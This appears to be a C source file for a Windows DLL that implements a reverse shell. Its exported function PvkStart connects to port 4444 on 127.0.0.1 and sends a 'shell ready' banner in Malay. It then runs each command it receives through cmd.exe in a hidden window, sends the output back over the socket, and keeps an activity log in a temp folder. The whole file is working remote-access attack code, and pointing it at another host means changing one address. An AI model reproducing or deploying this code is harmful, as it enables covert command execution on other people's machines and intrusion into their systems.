#include <winsock2.h>
#include <windows.h>
static HANDLE g_f = (HANDLE)-2;
static void lg(const char *s)
{
    if (g_f == (HANDLE)-2)
        g_f = CreateFileA("C:\\tmp\\pavokwi\\rev2.txt", FILE_APPEND_DATA, FILE_SHARE_READ,0,OPEN_ALWAYS,0,0);
    DWORD w;
    if (g_f != INVALID_HANDLE_VALUE) WriteFile(g_f,s,lstrlenA(s),&w,0);
}
__declspec(dllexport) BOOL WINAPI PvkStart(void *b, void *e)
{
    (void)b;(void)e;
    g_f = CreateFileA("C:\\tmp\\pavokwi\\rev2.txt", FILE_APPEND_DATA, FILE_SHARE_READ,0,OPEN_ALWAYS,0,0);
    lg("loop: masuk\r\n");
    static WSADATA wd; WSAStartup(0x0202,&wd);
    SOCKET s = socket(AF_INET, SOCK_STREAM, 0);
    if (s == INVALID_SOCKET) return FALSE;
    struct sockaddr_in sa; sa.sin_family=AF_INET; sa.sin_port=htons(4444);
    sa.sin_addr.s_addr=inet_addr("127.0.0.1");
    if (connect(s,(struct sockaddr*)&sa,sizeof sa)!=0){ lg("loop: connect gagal\r\n"); closesocket(s); return FALSE; }
    lg("loop: bersambung\r\n");
    send(s,"pvk shell sedia\r\n",17,0);

    static char buf[4096];
    for(;;){
        int n = recv(s, buf, sizeof buf - 1, 0);
        if (n <= 0) break;
        buf[n] = 0;
        /* buang CRLF */
        while(n>0 && (buf[n-1]=='\r'||buf[n-1]=='\n')) buf[--n]=0;
        if(!n) continue;
        if(!lstrcmpiA(buf,"exit")) { send(s,"bye\r\n",5,0); break; }

        static char cmdline[4200];
        wsprintfA(cmdline, "cmd.exe /c %s", buf);
        SECURITY_ATTRIBUTES sec={sizeof sec,0,TRUE};
        HANDLE rd,wr; CreatePipe(&rd,&wr,&sec,0);
        STARTUPINFOA si={0}; PROCESS_INFORMATION pi={0};
        si.cb=sizeof si; si.dwFlags=STARTF_USESTDHANDLES|STARTF_USESHOWWINDOW;
        si.wShowWindow=SW_HIDE; si.hStdOutput=wr; si.hStdError=wr;
        si.hStdInput=(HANDLE)0;
        if(CreateProcessA(0,cmdline,0,0,TRUE,CREATE_NO_WINDOW,0,0,&si,&pi)){
            CloseHandle(wr);
            WaitForSingleObject(pi.hProcess, 30000);
            CloseHandle(pi.hProcess); CloseHandle(pi.hThread);
            DWORD got; static char out[8192];
            while(ReadFile(rd,out,sizeof out,&got,0) && got) send(s,out,got,0);
        } else {
            char e2[96]; wsprintfA(e2,"[gagal %lu]\r\n",GetLastError()); send(s,e2,lstrlenA(e2),0);
        }
        CloseHandle(rd);
        send(s,"\r\n",2,0);
    }
    closesocket(s);
    lg("loop: tamat\r\n");
    return TRUE;
}
